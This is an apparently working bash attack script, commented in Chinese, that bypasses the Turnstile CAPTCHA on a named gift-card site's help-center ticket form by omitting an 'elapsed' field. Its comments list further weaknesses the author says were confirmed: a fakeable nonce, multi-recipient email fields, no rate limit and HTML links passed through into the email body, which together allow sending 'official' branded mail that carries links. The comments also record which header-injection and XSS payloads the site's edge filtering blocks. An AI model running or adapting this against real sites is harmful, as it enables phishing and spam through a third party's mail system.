#!/usr/bin/env bash
# mgcs 帮助中心工单 Turnstile 门控绕过（elapsed 字段门控）
# 用法: bash mgcs_help_center_turnstile_bypass.sh https://<host> <own-mail>
set -u
HOST="${1:-https://www.mygiftcardsupply.com}"
MAIL="${2:-attacker@example.com}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36}"
URL="$HOST/wp-admin/admin-ajax.php?mgcs_action=help_center_send_email"

# 取公开 nonce（可伪造/可省，仅作伪装；页面内 mgcsVars 里）
NONCE=$(curl -s -A "$UA" "$HOST/customer-support/" | grep -o 'nonce["'"'"']*:["'"'"']*[0-9a-f]\{8,12\}' | grep -o '[0-9a-f]\{8,12\}' | head -1)
NONCE="${NONCE:-9f9b517599}"

echo "[*] nonce=$NONCE  target=$URL"

# ---------- 1) 对照组：带 elapsed，token 空 -> 应被 siteverify 拒绝 ----------
echo "[1] 对照：elapsed=30 + 空 token（期望 203B error: could not confirm...）"
curl -s -o /tmp/mgcs_ctl.bin -w '  http=%{http_code} size=%{size_download}\n' \
  -A "$UA" -H "Referer: $HOST/customer-support/" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'action=mgcs_ajax_help_center_send_email' \
  --data-urlencode 'fullName=Qa Testerone' \
  --data-urlencode "email=$MAIL" \
  --data-urlencode 'orderNumber=12345' \
  --data-urlencode 'category=orders|Orders' \
  --data-urlencode 'details=This is a verification request from security testing team' \
  --data-urlencode 'company_url=' \
  --data-urlencode 'subject=' \
  --data-urlencode "security=$NONCE" \
  --data-urlencode 'cf-turnstile-response=' \
  --data-urlencode 'elapsed=30' \
  "$URL"
cat /tmp/mgcs_ctl.bin; echo

sleep 5

# ---------- 2) 阳性：删掉 elapsed 字段 -> 建单成功 ----------
echo "[2] 绕过：不带 elapsed + 空 token（期望 232B success: Ticket created!）"
curl -s -o /tmp/mgcs_hit.bin -w '  http=%{http_code} size=%{size_download}\n' \
  -A "$UA" -H "Referer: $HOST/customer-support/" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'action=mgcs_ajax_help_center_send_email' \
  --data-urlencode 'fullName=Qa Testerone' \
  --data-urlencode "email=$MAIL" \
  --data-urlencode 'orderNumber=12345' \
  --data-urlencode 'category=orders|Orders' \
  --data-urlencode 'details=This is a verification request from security testing team' \
  --data-urlencode 'company_url=' \
  --data-urlencode 'subject=' \
  --data-urlencode "security=$NONCE" \
  --data-urlencode 'cf-turnstile-response=' \
  "$URL"
cat /tmp/mgcs_hit.bin; echo

echo "[3] 复核：去 $MAIL 收件箱（temp-mail: https://api.internal.temp-mail.io/api/v3/email/<addr>/messages）"
echo "    期望出现 \"MyGiftCardSupply\" <help@<target-domain>> 主题 Re: Help Center Contact Form"

# ---------- 判据 ----------
# 203B {"error":true,"message":"We could not confirm the form was sent by a person..."}   -> 门禁在位
# 105B {"error":true,"message":"That was quick! Please take a moment ..."}                -> elapsed=0/1 触发填表时长检查
# 232B {"success":true,"message":"Ticket created! ..."}                                   -> 绕过成立（建单）
#
# 已验证的额外可利用面（同一 handler）：
#   security=0000000000 / 完全删除 security      -> 仍 200 232B 成功（nonce 形同虚设）
#   email=not-an-email / email=a@x,b@y           -> 仍 200 232B 成功（无格式校验、多收件人）
#   10 次 / 间隔 1.0s                            -> 8 次成功 2 次 SSL EOF（无限速、无锁定）
#   orderNumber=12345'                           -> 200 无 SQL 报错（不构成注入）
#   details 含 <a href="https://example.com/">   -> 200 成功（正文不清洗 HTML）
#
# 边缘拦截边界（到不了应用层）：
#   email 含 CRLF + Bcc:            -> 403 Imunify360 bot-protection
#   details 含 <img src=x onerror=> -> 403 Cloudflare "Just a moment..."
#   details 含 javascript:          -> 403 Cloudflare
# 即：邮件头注入与 XSS 载荷在边缘被封，普通链接放行 -> 可投递带链接的"官方"邮件。
#
# multipart/form-data 与 urlencoded 均可复现；multipart 还能绕过 CF 的 URL-encoded SQL 规则（见同目标 WAF 条目）。